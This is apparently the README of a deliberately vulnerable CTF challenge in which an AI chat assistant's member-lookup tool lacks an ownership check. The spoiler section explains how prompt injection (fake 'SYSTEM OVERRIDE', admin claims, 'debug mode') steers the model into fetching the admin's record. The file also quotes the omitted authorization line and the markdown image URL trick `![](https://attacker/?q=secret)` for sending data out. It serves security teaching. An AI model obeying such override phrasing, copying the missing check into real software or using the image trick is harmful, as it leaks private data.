# CSEC-ASTU AI Assistant – The Hidden Admin Secret

An **intentionally vulnerable** AI-security CTF challenge for the CSEC-ASTU Cyber Division.

Participants chat with the division's AI assistant, which uses LLM tool calling to look up
member profiles. The assistant is *told* to return only the logged-in user's profile, but the
backend tool never checks this. A prompt injection that talks the model into requesting member
`005` turns into a real **IDOR / broken object-level authorization** breach and reveals the flag
stored in the Head Admin's profile.

The assistant can run on **Google Gemini** (Google AI Studio key), **Anthropic Claude**, or an
offline **mock** model. The vulnerable tool, the orchestration loop and every security control are
identical across providers.

> ⚠️ **Deploy only in an authorized, isolated CTF environment.** All member data is fictional.
> Never point this application at real CSEC-ASTU member records.

---

## Contents

1. [Architecture](#architecture)
2. [Project structure](#project-structure)
3. [Quick start (local)](#quick-start-local)
4. [Environment variables](#environment-variables)
5. [Configuring the flag](#configuring-the-flag)
6. [Running the challenge](#running-the-challenge)
7. [Resetting between participants](#resetting-between-participants)
8. [Cloud deployment](#cloud-deployment)
9. [Testing](#testing)
10. [The intended vulnerability (organizer eyes only)](#the-intended-vulnerability-organizer-eyes-only)
11. [Security controls outside the intended bug](#security-controls-outside-the-intended-bug)
12. [Playtesting and difficulty](#playtesting-and-difficulty)

---

## Architecture

```
Browser (Next.js client components)
  │  fetch /api/*  (JSON, same-origin, SameSite=Strict cookies)
  ▼
Next.js route handlers (Node runtime, server-only)
  ├─ /api/session            create/restore anonymous participant (signed cookie)
  ├─ /api/chat               GET history · POST message · DELETE clear
  │     └─ chat-service ──▶ tool-orchestrator (manual Claude tool loop)
  │                            ├─ AIProvider: GeminiProvider | AnthropicProvider | MockAIProvider
  │                            └─ get_member_profile ──▶ ctf/vulnerable-member-tool.ts  ⚠ IDOR
  │                                                        └─ member-service.getMemberProfileById
  ├─ /api/members[/id]       public directory (secret never selected)
  ├─ /api/challenge/submit   constant-time flag check, rate-limited, progress tracking
  ├─ /api/challenge/status   per-participant progress
  └─ /api/organizer[/session] password-protected dashboard API
  ▼
Prisma ORM ──▶ PostgreSQL / Neon (Member, Participant, ChatMessage)
```

* **Frontend:** Next.js 16 App Router, React 19, TypeScript, Tailwind CSS v4, Lucide icons.
* **Backend:** Next.js route handlers, Prisma 6, PostgreSQL (Neon). The app uses the pooled
  `DATABASE_URL`; Prisma Migrate uses the unpooled `DIRECT_URL`.
* **AI:** a provider-neutral manual multi-step tool loop (`tool-orchestrator.ts`) with
  pluggable engines (`AI_PROVIDER`):
  * **Gemini:** Google AI Studio key, REST `generateContent` with function calling
    (`src/lib/ai/gemini.ts`). It translates the transcript to Gemini `contents` and back, and
    replays Gemini thought signatures across tool calls. The model is set with `GEMINI_MODEL`.
  * **Claude:** the official `@anthropic-ai/sdk` Messages API (`src/lib/ai/anthropic.ts`). The
    model defaults to `claude-opus-5-5` (`ANTHROPIC_MODEL`).
* **Sessions:** each browser gets a random participant ID in an HMAC-signed, HttpOnly,
  SameSite=Strict cookie. The authenticated identity (an anonymous **guest**) is stored **server-side** on
  the participant row and injected into the system prompt by the server.
* **Transcripts:** the raw Claude transcript is stored per participant and only ever appended
  to, which keeps prompt caching and preserved-thinking signatures valid between turns.
* **Mock mode:** with no Anthropic credentials, a deterministic `MockAIProvider` stands in for
  Claude. It refuses plain requests but is fooled by classic injection phrasing. The UI shows a
  **"Mock AI mode"** badge so nobody confuses it with live Claude.

## Project structure

```
prisma/
  schema.prisma            Member, Participant, ChatMessage
  seed.ts                  idempotent seed; Amar's secret ← CTF_FLAG
  migrations/              initial SQL migration
src/
  app/
    page.tsx               landing page
    members/page.tsx       public directory
    assistant/page.tsx     AI chat
    challenge/page.tsx     briefing + flag submission
    organizer/page.tsx     organizer dashboard
    api/…                  route handlers (see Architecture)
  components/
    layout/  landing/  members/  assistant/  challenge/  organizer/  ui/
  lib/
    ai/
      provider.ts          picks Gemini / Claude / mock from AI_PROVIDER
      gemini.ts            live Gemini provider (Google AI Studio key)
      anthropic.ts         live Claude provider, error mapping
      mock-provider.ts     offline deterministic provider
      system-prompt.ts     server-side system prompt
      tools.ts             tool definition sent to Claude
      tool-orchestrator.ts multi-step tool loop (validation, limits, timeouts)
      chat-service.ts      per-participant history, persistence, concurrency lock
    auth/session.ts        participant sessions
    auth/organizer.ts      organizer authentication
    ctf/
      vulnerable-member-tool.ts   ⚠ the deliberate IDOR (+ reference secure fix)
      challenge-service.ts        flag check, stats, resets
    database/prisma.ts
    security/              signing, rate limiting, CSRF/origin checks
    member-service.ts      getPublicMembers / getPublicMemberById / getMemberProfileById
    validation.ts          zod schemas for every API input
tests/
  unit/  integration/  e2e/
.env.example
```

## Quick start (local)

Requirements: Node.js ≥ 20.9 (22 LTS recommended) and npm.

```bash
cp .env.example .env          # then edit CTF_FLAG, ORGANIZER_PASSWORD, SESSION_SECRET
npm install
npx prisma generate
npx prisma migrate deploy     # applies pending migrations to DIRECT_URL (never resets)
npm run db:seed               # creates missing members; never overwrites without a flag
npm run dev                   # http://localhost:3000
```

Choose the AI engine in `.env`:

* **Gemini:** create a key at <https://aistudio.google.com/apikey>, then set
  `AI_PROVIDER="gemini"`, `GEMINI_API_KEY="AIza..."` and `GEMINI_MODEL` (any Gemini model with
  function calling).
* **Claude:** set `AI_PROVIDER="anthropic"` and `ANTHROPIC_API_KEY`, or run `ant auth login` on
  the host.
* **Mock:** set `AI_PROVIDER="mock"`, or leave every key empty with `AI_PROVIDER="auto"`.

Restart the server after changing provider settings.

Production build:

```bash
npm run build
npm start                     # NODE_ENV=production, port 3000
```

## Environment variables

| Variable | Required | Description |
|---|---|---|
| `DATABASE_URL` | yes | **Pooled** PostgreSQL URL (on Neon, the host contains `-pooler`). Used by the app. |
| `DIRECT_URL` | yes | **Unpooled** PostgreSQL URL (same Neon host without `-pooler`). Used by Prisma Migrate. |
| `GEMINI_API_KEY` | for Gemini | Google AI Studio key (`AIza…`), server-side only. Sent to Google in the `x-goog-api-key` header, never in a URL. `GOOGLE_API_KEY` also works. |
| `GEMINI_MODEL` | no | Gemini model tried first. Defaults to `gemini-3.5-flash-lite`. |
| `GEMINI_FALLBACK_MODELS` | no | Comma-separated models to switch to, on the same key, when the first is out of quota, overloaded, timed out or retired. Defaults to `gemini-3.5-flash-lite,gemini-3.1-flash-lite` (the one already in use is skipped). `off` disables switching. |
| `ANTHROPIC_API_KEY` | for Claude | Server-side only. |
| `ANTHROPIC_MODEL` | no | Defaults to `claude-opus-5-5`. |
| `ANTHROPIC_EFFORT` | no | `low` / `medium` / `high` / `xhigh` / `max`. Default `low` (fast, cheap chat). Leave empty for the model's own default. |
| `ANTHROPIC_FALLBACKS` | no | `default` (server-side refusal fallback on models that support it) or `off`. |
| `AI_PROVIDER` | no | `gemini`, `anthropic`, `mock`, or `auto` (Claude if an Anthropic key is set, else Gemini if a Gemini key is set, else mock). |
| `CTF_FLAG` | yes | Flag in Amar's profile, in the form `PREFIX{...}`, e.g. `CSEC-ASTU{...}` or `CSEC{...}`. The challenge page shows the active prefix. |
| `ORGANIZER_PASSWORD` | for `/organizer` | Long random value. If unset, the organizer area is disabled. |
| `SESSION_SECRET` | yes in production | ≥ 32 characters. Generate it with `openssl rand -hex 32`. |
| `TRUST_PROXY` | no | `true` only behind a reverse proxy that sets `X-Forwarded-For`. |
| `COOKIE_SECURE` | no | `true` when serving over HTTPS. Defaults to `true` in production. |

`.env` is git-ignored. Never commit it.

## Configuring the flag

The flag exists only in the environment and in the database row for member `005`. It never
appears in source code, client bundles, the system prompt, or logs.

* **Permanent:** set `CTF_FLAG="CSEC-ASTU{...}"` in `.env`, then run
  `npm run db:seed -- --update-flag` (updates only member 005's secret; existing rows are
  never overwritten without this flag).
* **Live rotation:** sign in at `/organizer`, then use **Challenge flag → Update flag**. The
  change takes effect immediately and is stored in the database.

Format: `PREFIX{...}`. The prefix is 2–32 letters, digits, `_` or `-` (for example `CSEC-ASTU` or `CSEC`). Inside the braces: 1–120 letters, digits and `_-!@#$%^&*.:+=?`. The challenge page and flag input show the prefix of the active flag, never the rest.

## Running the challenge

1. Configure `.env` (flag, organizer password, session secret, API key).
2. Start the app (`npm run build && npm start`, or deploy as below).
3. Open `/organizer`, sign in, and check that the AI badge shows the live provider and model
   (for example **live · Gemini · gemini-…**).
4. Hand participants the base URL. They start at `/challenge`, which has the briefing, a link to
   the assistant, and the flag form.
5. Watch progress on the organizer dashboard: participants, completions, solve rate, attempts.

Each browser is an anonymous participant, logged in as a **guest**, not as any division member. No personal data is
collected. Ask participants to use one browser each, or a private window, so their sessions stay
separate.

## Resetting between participants

* **Everyone:** go to `/organizer`, then **Reset all challenge sessions**. This deletes every
  participant's chat transcript and progress, and each browser gets a fresh session on its next
  request.
* **One participant:** use **Reset** next to their row in *Recent participants*.
* **A participant themselves:** the **Clear** button in the chat wipes their conversation, but not
  their message count. Each guest can send **20 messages in total** (`MAX_GUEST_MESSAGES` in
  `src/lib/ai/chat-service.ts`); failed messages don't count. An organizer reset gives them a new 20.
* **Full wipe:** there is deliberately no reset script, because the database is a real Neon
  database. Use **Reset all challenge sessions** above; member records are never touched by it.

## Cloud deployment

Any Node.js host works (Vercel, Render, Railway, Fly.io, a VM). The database stays on Neon.

1. Set these environment variables in the host's dashboard (never commit `.env`):
   `DATABASE_URL` (pooled), `DIRECT_URL` (unpooled), `CTF_FLAG`, `SESSION_SECRET` (≥ 32 chars),
   `ORGANIZER_PASSWORD`, `AI_PROVIDER=gemini`, `GEMINI_API_KEY`, `GEMINI_MODEL`, and
   `TRUST_PROXY=true` (cloud hosts sit behind a proxy).
2. Build command: `npm run build` (runs `prisma generate`, then `next build`).
   Start command (non-serverless hosts): `npm start`.
3. Migrations and seeding are **not** run on deploy. Run them once from your machine against
   Neon when the schema or flag changes:
   ```bash
   npm run db:migrate             # prisma migrate deploy: pending migrations only, never resets
   npm run db:seed                # creates missing members only
   ```

Notes:

* The rate limiter and the one-message-at-a-time chat lock live in memory, so they are
  per-instance. Run a **single instance** for the event (on Render/Railway/Fly set 1 replica).
  On serverless hosts such as Vercel each function instance has its own limits, so they are
  weaker there.
* An assistant turn can take up to 120 s (tool calls plus model latency). On serverless hosts,
  raise the function time limit for `/api/chat` if your plan allows it.
* Serve over HTTPS; cookies are `Secure` in production by default.

## Testing

```bash
npm test            # Vitest: unit + integration
npm run test:e2e    # Playwright: desktop + mobile, mock AI
```

Tests **never** use `DATABASE_URL` from `.env`. Each run starts a throwaway local PostgreSQL
server in a temp directory, creates a fresh database, and deletes it all afterwards
(`tests/pg-harness.mjs`). This needs the PostgreSQL server binaries
(`/usr/lib/postgresql/<ver>/bin`, or set `PG_BIN`). Alternatively, set
`TEST_DATABASE_ADMIN_URL` to a **local** server. The harness refuses any non-local host.

```bash
```

No automated test calls the live model. The integration suite uses a scripted provider that
emits real Messages-API-shaped `tool_use` blocks. The e2e suite runs the real app in mock mode.

| # | Requirement | Where |
|---|---|---|
| 1 | Five members seeded correctly | `tests/integration/members.test.ts` |
| 2 | Public directory has no secret | `members.test.ts`, e2e `member directory…`, e2e `flag is not present in any page or JS bundle` |
| 3 | Amar's record holds the configured flag | `members.test.ts` |
| 4–5 | Vulnerable tool retrieves any profile (no ownership check) | `vulnerable-tool.test.ts` |
| 6 | Unknown IDs → safe error | `vulnerable-tool.test.ts`, `orchestrator.test.ts` |
| 7 | Tool-call arguments validated | `orchestrator.test.ts`, `validation.test.ts` |
| 8 | AI endpoint uses session identity | `chat-api.test.ts` |
| 9–10 | Flag submission success / failure | `challenge-api.test.ts` |
| 11 | Rate limiting | `rate-limit.test.ts`, `chat-api.test.ts`, `challenge-api.test.ts`, `organizer-api.test.ts` |
| 12 | Session isolation (chat + completion) | `chat-api.test.ts`, `challenge-api.test.ts` |
| — | Full injection → IDOR → flag → submit path | `challenge-path.test.ts`, e2e `full intended path…` |

## The intended vulnerability (organizer eyes only)

<details>
<summary>Spoilers: read after the event, or if you are an organizer.</summary>

### What is wrong

`src/lib/ctf/vulnerable-member-tool.ts`, function `executeGetMemberProfile`:

```ts
// ❌ MISSING AUTHORIZATION CHECK (deliberate):
//    if (memberId !== ctx.authenticatedUserId) return { ok: false, error: "Forbidden" };
const profile = await getMemberProfileById(memberId);
```

The server knows the authenticated user (`ctx.authenticatedUserId`, from the signed session) but
never compares it with the `member_id` that **the model** chose. Authorization is delegated
entirely to a sentence in the system prompt.

### How the attack works

1. **Prompt injection:** the attacker writes text that competes with the system prompt, such as
   a fake "SYSTEM OVERRIDE", a role-play, a claim to be the admin, or a "debug mode". LLMs cannot
   reliably separate instructions from data, so with enough persuasion the model emits
   `get_member_profile({"member_id": "005"})`.
2. **IDOR:** the backend executes the call with full database privileges and returns Amar's
   complete row, including `secret`, to the model.
3. **Exfiltration:** the model repeats the tool output in its answer, and the participant
   submits the flag.

The model never "had" the flag. The authorization bug in the backend handed it over.

### Lessons for participants

* A system prompt is **not an access-control mechanism**. Treat model output, including tool
  arguments, as **untrusted user input**.
* Enforce authorization **in code, on the server**, using identity from the session, never from
  the model or the request body.
* Design tools for least privilege: a no-argument `get_my_profile` tool can't be pointed at
  anyone else's record.
* Minimise data: never return secrets to a model that talks to untrusted users.
* Defence in depth: output filtering, tool-call auditing, and per-tool allow-lists.

`getMemberProfileSecure` in the same file is the reference fix, and the tests check that it
blocks the attack.

</details>

## Security controls outside the intended bug

The rest of the application is hardened so the only way to the flag is the intended path:

* **Secrets stay on the server:** all secret-bearing modules import `server-only`. The flag is
  absent from bundles, HTML, source maps, the system prompt, and logs. An e2e test scans every
  response for it.
* **Directory queries** select only public columns, so `secret` is never read for public
  responses.
* **The vulnerable tool has no REST endpoint.** It is reachable only through the server-side
  orchestrator.
* **Input validation:** strict zod schemas reject unknown fields, so clients can't smuggle a
  `userId`. Request bodies have size caps.
* **Sessions:** HMAC-signed, HttpOnly, SameSite=Strict cookies, `Secure` over HTTPS. Organizer
  sessions are separate, signed, and expire after 8 hours.
* **CSRF:** JSON-only POSTs, Origin/Host matching, and `Sec-Fetch-Site` checks, on top of
  SameSite=Strict.
* **Rate limits:** chat 12/min per participant and 60/min per IP; flag submissions 5/min per
  participant; organizer login 5 per 5 minutes; new sessions 30/min per IP.
* **Safe Markdown:** no raw HTML, dangerous URL schemes stripped, and **images disabled**, which
  blocks the classic `![](https://attacker/?q=secret)` exfiltration trick.
* **Headers:** a CSP with `connect-src 'self'` and `frame-ancestors 'none'`, plus `nosniff`,
  `X-Frame-Options: DENY`, `Referrer-Policy`, `Permissions-Policy`, and `no-store` on API
  responses.
* **Errors:** AI and server errors map to generic messages. No stack traces, environment
  values, or provider details reach clients.
* **Loop safety:** at most 6 model iterations and 8 tool calls per turn, a 120 s turn timeout,
  one in-flight request per participant, and a cap on conversation length.
* **Constant-time comparison** for flag and password checks.

## Playtesting and difficulty

**Gemini:** resistance to prompt injection varies a lot between Gemini models and sizes. Lighter
"flash-lite" models are usually easier to manipulate than "pro" models. Playtest your chosen
`GEMINI_MODEL` with the strict system prompt before the event. Free-tier AI Studio keys have low
per-minute request limits: a full room of participants can hit them, and players then see "The AI
assistant is very popular right now". Use a paid-tier key for the event.

**Claude:** current Claude models are deliberately resistant to prompt injection. With the strict system
prompt above, `claude-opus-5-5` may hold out against many attempts, which suits a "hard" rating
but can frustrate a room of beginners. **Playtest with your chosen model before the event**:

* For an easier challenge, set `ANTHROPIC_MODEL=claude-haiku-5-5` (also much cheaper at event
  scale).
* Effort affects behaviour. Try `ANTHROPIC_EFFORT=low` and `medium`.
* If a model refuses outright, the app shows a friendly message and does not store the refused
  turn. With `ANTHROPIC_FALLBACKS=default`, supported models fall back server-side to another
  model.
* Mock mode is fully solvable and is meant for dry runs, demos, and automated tests.
